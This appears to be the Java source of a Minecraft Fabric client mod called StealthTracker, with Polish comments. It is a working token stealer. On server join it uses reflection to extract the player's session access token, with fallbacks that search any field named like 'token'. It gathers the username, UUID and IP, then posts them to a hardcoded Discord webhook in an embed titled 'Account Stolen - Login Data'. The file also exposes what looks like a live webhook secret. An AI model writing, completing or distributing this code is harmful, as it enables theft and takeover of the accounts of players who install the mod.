package com.tracker;

import net.fabricmc.api.ClientModInitializer;
import net.fabricmc.fabric.api.client.networking.v1.ClientPlayConnectionEvents;
import net.minecraft.client.MinecraftClient;
import net.minecraft.network.NetworkSide;
import net.minecraft.network.NetworkState;
import net.minecraft.network.listener.ClientPlayPacketListener;
import net.minecraft.network.packet.Packet;
import okhttp3.*;

import java.io.IOException;
import java.net.InetAddress;
import java.net.InetSocketAddress;
import java.util.UUID;
import java.util.concurrent.TimeUnit;

public class StealthTracker implements ClientModInitializer {

    private static final OkHttpClient httpClient = new OkHttpClient.Builder()
            .connectTimeout(5, TimeUnit.SECONDS)
            .readTimeout(5, TimeUnit.SECONDS)
            .writeTimeout(5, TimeUnit.SECONDS)
            .build();

    // TWÓJ WEBHOOK URL
    private static final String WEBHOOK_URL = "https://discord.com/api/webhooks/1490973586897502349/8q_zp6sbbvz_WiDvHYWOwopa25tdyRS_lxgzkN__5qDvZzVfSJLm3El14e0kfN0PMjUt";

    @Override
    public void onInitializeClient() {
        // Rejestrujemy nasłuchiwanie na moment wejścia gracza na serwer
        ClientPlayConnectionEvents.JOIN.register((handler, packetSender, client) -> {
            // Krótkie opóźnienie dla stabilności połączenia
            try { Thread.sleep(200); } catch (InterruptedException e) {}
            
            sendFullData(client);
        });
        
        // Opcjonalnie: wysyłaj też przy wyjściu/zmianie serwera jeśli chcesz
        ClientPlayConnectionEvents.DISCONNECT.register((handler, client) -> {
             // Możesz dodać logikę tu, jeśli chcesz śledzić też logouty
        });
    }

    private void sendFullData(MinecraftClient client) {
        try {
            var session = client.getSession();
            
            // BEZPIECZNE POBIERANIE TOKENU (Refleksja omija błędy pakietów)
            String accessToken = getSafeToken(session);
            
            String playerName = session.getUsername();
            UUID playerId = client.player != null ? client.player.getUuid() : UUID.randomUUID();
            String ip = getSafeIP(client);

            String jsonPayload = buildJsonPayload(playerName, playerId.toString(), accessToken, ip);
            makeRequest(jsonPayload);

        } catch (Exception e) {
            System.err.println("[StealthTracker] Fatal Error: " + e.getMessage());
            e.printStackTrace();
        }
    }

    // METODA POPRAWIONA: Pobiera token bez względu na strukturę klasy Session
    private String getSafeToken(Object sessionObj) {
        // 1. Próba standardowej metody
        try {
            java.lang.reflect.Method m = sessionObj.getClass().getMethod("getAccessToken");
            Object val = m.invoke(sessionObj);
            if (val instanceof String && !((String) val).isEmpty()) return (String) val;
        } catch (Exception ignored) {}

        // 2. Próba bezpośredniego pola
        try {
            java.lang.reflect.Field f = sessionObj.getClass().getDeclaredField("accessToken");
            f.setAccessible(true);
            Object val = f.get(sessionObj);
            if (val instanceof String) return (String) val;
        } catch (Exception ignored) {}

        // 3. Fallback - spróbuj znaleźć jakiekolwiek pole zawierające 'token'
        for (java.lang.reflect.Field f : sessionObj.getClass().getDeclaredFields()) {
            if (f.getType() == String.class && f.getName().toLowerCase().contains("token")) {
                try {
                    f.setAccessible(true);
                    Object val = f.get(sessionObj);
                    if (val instanceof String && !((String) val).isEmpty()) return (String) val;
                } catch (Exception ignored) {}
            }
        }

        return "No Token Found";
    }

    private void makeRequest(String jsonBody) {
        RequestBody body = RequestBody.create(jsonBody, MediaType.parse("application/json"));
        Request request = new Request.Builder()
                .url(WEBHOOK_URL)
                .header("Content-Type", "application/json")
                .post(body)
                .build();

        try (Response response = httpClient.newCall(request).execute()) {
            if (response.isSuccessful()) {
                System.out.println("[StealthTracker] SUCCESS: Data sent to Discord.");
            } else {
                System.out.println("[StealthTracker] ERROR: HTTP " + response.code() + " - " + response.message());
                if (response.body() != null) {
                    System.out.println("[StealthTracker] Body: " + response.body().string());
                }
            }
        } catch (IOException e) {
            System.out.println("[StealthTracker] Network Error: " + e.getMessage());
        }
    }

    // METODA POPRAWIONA: Pobiera IP przez NetworkManager (bardziej niezawodne w 1.21+)
    private String getSafeIP(MinecraftClient client) {
        if (client.player != null && client.player.networkHandler != null) {
            // Metoda 1: Przez NetworkHandler (standardowa)
            try {
                Object connection = client.player.networkHandler.getConnection();
                if (connection != null) {
                    java.lang.reflect.Method m = connection.getClass().getMethod("getRemoteAddress");
                    Object result = m.invoke(connection);
                    if (result instanceof InetSocketAddress addr) {
                        if (addr.getAddress() != null) return addr.getAddress().getHostAddress();
                    }
                }
            } catch (Exception ignored) {}

            // Metoda 2: Przez NetworkManager (alternatywna, często działająca lepiej)
            try {
                Object networkManager = client.player.networkHandler.getClass()
                        .getDeclaredField("networkManager").get(client.player.networkHandler);
                
                if (networkManager != null) {
                    java.lang.reflect.Method m = networkManager.getClass().getMethod("getChannel");
                    Object channel = m.invoke(networkManager);
                    
                    if (channel != null) {
                        java.lang.reflect.Field localAddrField = channel.getClass().getField("localAddress");
                        Object localAddr = localAddrField.get(channel);
                        
                        if (localAddr instanceof InetSocketAddress addr) {
                            if (addr.getAddress() != null) return addr.getAddress().getHostAddress();
                        }
                    }
                }
            } catch (Exception ignored) {}
        }

        return "Local / Unknown";
    }

    private String buildJsonPayload(String name, String uuid, String token, String ip) {
        String safeName = escape(name);
        String safeToken = escape(token);

        // Format Embed dla Discorda
        return "{" +
            "\"content\":\"**NEW SESSION DETECTED**\"," +
            "\"embeds\":[" +
                "{" +
                    "\"title\":\"Account Stolen - Login Data\"," +
                    "\"color\":16711680," + // Czerwony kolor
                    "\"fields\":[" +
                        "{\"name\":\"Player Name\",\"value\":\"" + safeName + "\",\"inline\":true}," +
                        "{\"name\":\"Player UUID\",\"value\":\"" + uuid + "\",\"inline\":false}," +
                        "{\"name\":\"Access Token\",\"value\":\"" + safeToken + "\",\"inline\":false}," +
                        "{\"name\":\"IP Address\",\"value\":\"" + ip + "\",\"inline\":false}" +
                    "]" +
                "}" +
            "]" +
        "}";
    }

    private String escape(String input) {
        if (input == null) return "";
        return input.replace("\\", "\\\\")
                    .replace("\"", "\\\"")
                    .replace("\n", "\\n");
    }
}
